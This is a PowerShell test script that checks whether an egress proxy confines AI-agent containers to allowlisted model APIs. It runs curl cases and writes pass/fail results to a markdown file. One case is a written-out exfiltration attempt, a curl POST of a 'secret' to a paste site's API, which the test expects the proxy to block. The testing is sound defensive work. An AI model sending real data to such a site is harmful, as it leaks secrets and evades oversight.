<#
Phase 0.4 spike: prove the egress proxy blocks everything except allowlisted model APIs.
Runs a hardened test container on the internal network and records pass/fail to results.md.
#>
param([string]$Image = "curlimages/curl:latest")
$ErrorActionPreference = "Stop"
Set-Location $PSScriptRoot

docker compose up -d --quiet-pull 2>&1 | Out-Null
Start-Sleep -Seconds 4
$state = docker inspect -f '{{.State.Status}}' aiboard-egress-proxy
if ($state -ne "running") { throw "egress proxy not running (state: $state); see docker logs aiboard-egress-proxy" }

$net = "aiboard-egress-spike_agents"
$hardened = @(
  "--rm", "--network", $net,
  "--user", "1000:1000", "--cap-drop", "ALL", "--security-opt", "no-new-privileges",
  "--read-only", "--tmpfs", "/tmp:rw,nosuid,nodev,size=64m",
  "--pids-limit", "256", "--memory", "512m",
  "--entrypoint", "curl", $Image
)
$proxy = @("--proxy", "http://egress-proxy:3128")

$cases = @(
  @{ Name = "Direct internet, no proxy";        Args = @("-sS", "-m", "8", "-o", "/dev/null", "-w", "%{http_code}", "https://example.com");        Expect = "blocked" },
  @{ Name = "Non-allowlisted domain via proxy"; Args = $proxy + @("-sS", "-m", "8", "-o", "/dev/null", "-w", "%{http_code}", "https://example.com");   Expect = "blocked" },
  @{ Name = "Paste-site exfil via proxy";       Args = $proxy + @("-sS", "-m", "8", "-o", "/dev/null", "-w", "%{http_code}", "-d", "secret=x", "https://pastebin.com/api/api_post.php"); Expect = "blocked" },
  @{ Name = "Host gateway via proxy";           Args = $proxy + @("-sS", "-m", "8", "-o", "/dev/null", "-w", "%{http_code}", "http://host.docker.internal:8080/"); Expect = "blocked" },
  @{ Name = "Anthropic API via proxy";          Args = $proxy + @("-sS", "-m", "15", "-o", "/dev/null", "-w", "%{http_code}", "https://api.anthropic.com/v1/models"); Expect = "reached" },
  @{ Name = "OpenAI API via proxy";             Args = $proxy + @("-sS", "-m", "15", "-o", "/dev/null", "-w", "%{http_code}", "https://api.openai.com/v1/models"); Expect = "reached" },
  @{ Name = "ChatGPT backend via proxy";        Args = $proxy + @("-sS", "-m", "15", "-o", "/dev/null", "-w", "%{http_code}", "https://chatgpt.com/"); Expect = "reached" }
)

$rows = foreach ($c in $cases) {
  $out = (& docker run @hardened @($c.Args) 2>&1 | Out-String).Trim()
  # blocked  = proxy refused (403 / CONNECT 403) or no route/DNS without proxy.
  # reached  = an HTTP status from the real upstream server.
  # error    = anything else (e.g. proxy unreachable) — never counts as a pass.
  $got = if ($out -match 'response 403' -or $out -eq '403' -or $out -match 'Could not resolve host') { "blocked" }
         elseif ($LASTEXITCODE -eq 0 -and $out -match '^\d{3}$' -and $out -ne '000') { "reached" }
         else { "error" }
  $pass = if ($got -eq $c.Expect) { "PASS" } else { "FAIL" }
  $short = ($out -replace '\s+', ' ')
  if ($short.Length -gt 90) { $short = $short.Substring(0, 90) + "…" }
  [pscustomobject]@{ Case = $c.Name; Expect = $c.Expect; Got = $got; Result = $pass; Output = $short }
}

$rows | Format-Table -AutoSize | Out-String | Write-Host

$md = @("# 0.4 Egress proxy — results", "", "Run: $(Get-Date -Format 'yyyy-MM-dd HH:mm') · image ``$Image`` · hardened flags (non-root, cap-drop ALL, read-only, internal network)", "",
        "| Case | Expect | Got | Result | curl output |", "|---|---|---|---|---|")
$md += $rows | ForEach-Object { "| $($_.Case) | $($_.Expect) | $($_.Got) | **$($_.Result)** | ``$($_.Output)`` |" }
$md += @("", "Proxy decisions (squid access.log):", "", '```')
$md += (docker exec aiboard-egress-proxy tail -n 20 /var/log/squid/access.log 2>&1)
$md += '```'
$md | Set-Content -Encoding utf8 (Join-Path $PSScriptRoot "results.md")

if ($rows.Result -contains "FAIL") { exit 1 }
